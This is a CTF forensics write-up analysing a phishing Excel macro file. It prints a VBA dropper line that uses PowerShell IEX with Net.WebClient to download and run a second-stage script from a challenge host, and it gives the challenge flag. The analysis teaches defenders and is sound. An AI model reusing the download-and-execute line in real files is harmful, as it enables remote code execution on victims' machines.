# 🚩 CTF Writeup: The Suspicious Spreadsheet

**Category:** Forensics / Malware Analysis
**Difficulty:** Easy
**Challenge Artifact:** `challenge_1.xlsm`
**Goal:** Analyze the malicious document and retrieve the hidden flag.
**Descrption** A suspicious Excel spreadsheet has been intercepted from a phishing campaign targeting corporate employees. It is your job to analyze it.
---

## 1. Challenge Scenario

We intercepted a suspicious Excel file (`challenge_1.xlsm`) from a phishing campaign targeting our corporate employees. The email claimed to be an urgent invoice. Our job is to analyze the file, determine what it does, and find the flag hidden by the attacker.

## 2. Initial Assessment & Tooling

The file extension `.xlsm` indicates a **Microsoft Excel Macro-Enabled Workbook**. This is a common vector for malware, where attackers use Visual Basic for Applications (VBA) scripts to download viruses.

**Safety First:**

* **Do not open** the file by double-clicking it. This would execute the code.
* **Tool Used:** We used `olevba` (from the `oletools` suite). This tool parses OLE files (like Excel) to extract and display VBA code without executing it.

## 3. Step-by-Step Analysis

### Step 1: Extracting the Macros

We ran the following command in the terminal to dump the VBA source code:

```bash
olevba challenge_1.xlsm

```

**Findings:**
The tool successfully extracted several modules. We focused on `Module1`, which contained a function named `ExecuteProcess`.

### Step 2: Analyzing the VBA Logic

Upon inspecting the `ExecuteProcess` subroutine, we found the following critical lines:

```vba
Private Sub ExecuteProcess()
    ' ... variables declaration ...
    
    Dim plainText As String
    ' The malicious URL is plainly visible here
    plainText = "IEX (New-Object Net.WebClient).DownloadString('http://chall.secops.ospfteam.xyz/staging.ps1')"
    
    ' ... code continues ...
End Sub

```

**Code Interpretation:**

1. **`New-Object Net.WebClient`**: The script creates a web client to access the internet.
2. **`.DownloadString(...)`**: It attempts to download a file from `http://chall.secops.ospfteam.xyz/staging.ps1`.
3. **`IEX` (Invoke-Expression)**: It immediately executes the downloaded content as a PowerShell script.

This confirms the Excel file is a **dropper**—its only job is to download the "Second Stage" payload.

### Step 3: Retrieving the Second Stage

To find the flag, we need to know what is inside that downloaded script (`staging.ps1`). Since we identified the URL, we can download it manually using `curl` or a browser to inspect the source code safely.

*Command:*

```bash
curl http://chall.secops.ospfteam.xyz/staging.ps1

```

### Step 4: Inspecting the Payload (The Flag)

The downloaded `staging.ps1` file contained the following PowerShell code. The attacker made a critical mistake by leaving developer comments and hardcoded credentials in the script.

```powershell
# =================================================================
#  WARNING: DEV NOTES
#  Remember to mask these variables before public release!
# =================================================================
$Username = "sysadmin_hq"
$Password = "CyberSec_PAF{WHAT_AN_IDIOT_HACKER_HE_LEFT_HIS_CREDS_IN_CODE}"

```

The flag was found assigned to the `$Password` variable.

---

## 4. Solution & Verdict

The attacker failed to follow Operational Security (OPSEC) best practices. Instead of using a secure key exchange or fetching credentials dynamically, they hardcoded the password directly into the variables of the staging script.

**The Flag:**

```text
CyberSec_PAF{WHAT_AN_IDIOT_HACKER_HE_LEFT_HIS_CREDS_IN_CODE}

```

**Key Takeaways for Analysts:**

1. **Always check the strings:** Malware authors often leave URLs and paths in plain text.
2. **Follow the chain:** Droppers are rarely the end of the story; you must analyze the files they try to download.
3. **Read the comments:** Attackers often copy-paste code or leave debug notes that reveal their intent (or the flag!).